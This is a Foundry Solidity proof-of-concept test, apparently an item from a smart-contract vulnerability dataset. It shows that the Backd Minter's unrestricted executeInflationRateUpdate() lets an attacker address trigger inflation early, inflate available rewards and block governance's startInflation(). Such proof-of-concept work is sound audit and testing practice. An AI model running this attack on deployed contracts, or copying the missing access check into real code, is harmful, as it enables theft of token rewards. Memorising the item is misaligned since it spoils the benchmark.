// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2022-05-backd__H1
// Bug: Minter.executeInflationRateUpdate() is unrestricted and does not check lastEvent != 0, allowing anyone to trigger inflation updates before startInflation().
// Test: Calls executeInflationRateUpdate() as an unauthorized attacker at realistic block.timestamp, inflating totalAvailableToNow, ending initialPeriodEnded, and blocking startInflation().
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2022-05-backd/H1_Minter.sol";

contract MockRoleManager {
    address public governance;

    constructor(address _governance) {
        governance = _governance;
    }

    function hasRole(bytes32, address account) external view returns (bool) {
        return account == governance;
    }
}

contract MockAddressProvider {
    address public roleManager;

    constructor(address _roleManager) {
        roleManager = _roleManager;
    }

    function getAddress(bytes32) external view returns (address) {
        return roleManager;
    }
}

contract MockInflationManager {
    function checkpointAllGauges() external pure returns (bool) {
        return true;
    }
}

contract MockController {
    address public addressProvider;
    address public inflationManager;

    constructor(address _addressProvider, address _inflationManager) {
        addressProvider = _addressProvider;
        inflationManager = _inflationManager;
    }
}

contract MinterPocTest is Test {
    MockRoleManager roleManager;
    MockAddressProvider addressProvider;
    MockInflationManager inflationManager;
    MockController controller;
    Minter minter;

    address governance = address(0xA11CE);
    address attacker = address(0xBAD);

    function setUp() public {
        vm.warp(1_700_000_000);

        roleManager = new MockRoleManager(governance);
        addressProvider = new MockAddressProvider(address(roleManager));
        inflationManager = new MockInflationManager();
        controller = new MockController(address(addressProvider), address(inflationManager));

        minter = new Minter(
            365 days * 1e18, // _annualInflationRateLp
            365 days * 1e18, // _annualInflationRateKeeper
            365 days * 1e18, // _annualInflationRateAmm
            0.5e18,          // _annualInflationDecayLp
            0.5e18,          // _annualInflationDecayKeeper
            0.5e18,          // _annualInflationDecayAmm
            365 days * 2e18, // _initialPeriodKeeperInflation
            365 days * 2e18, // _initialPeriodAmmInflation
            1000e18,         // _nonInflationDistribution
            IController(address(controller))
        );
    }

    function test_executeInflationRateUpdate_bypassesStartInflationAndInflatesRewards() public {
        assertEq(minter.lastEvent(), 0);
        assertEq(minter.lastInflationDecay(), 0);
        assertEq(minter.totalAvailableToNow(), 0);
        assertFalse(minter.initialPeriodEnded());

        vm.prank(attacker);
        bool ok = minter.executeInflationRateUpdate();
        assertTrue(ok);

        assertEq(minter.lastEvent(), block.timestamp);
        assertEq(minter.lastInflationDecay(), block.timestamp);
        assertTrue(minter.initialPeriodEnded());
        assertGt(minter.totalAvailableToNow(), 0);

        // Governance can no longer call startInflation().
        vm.prank(governance);
        vm.expectRevert("Inflation has already started.");
        minter.startInflation();
    }
}
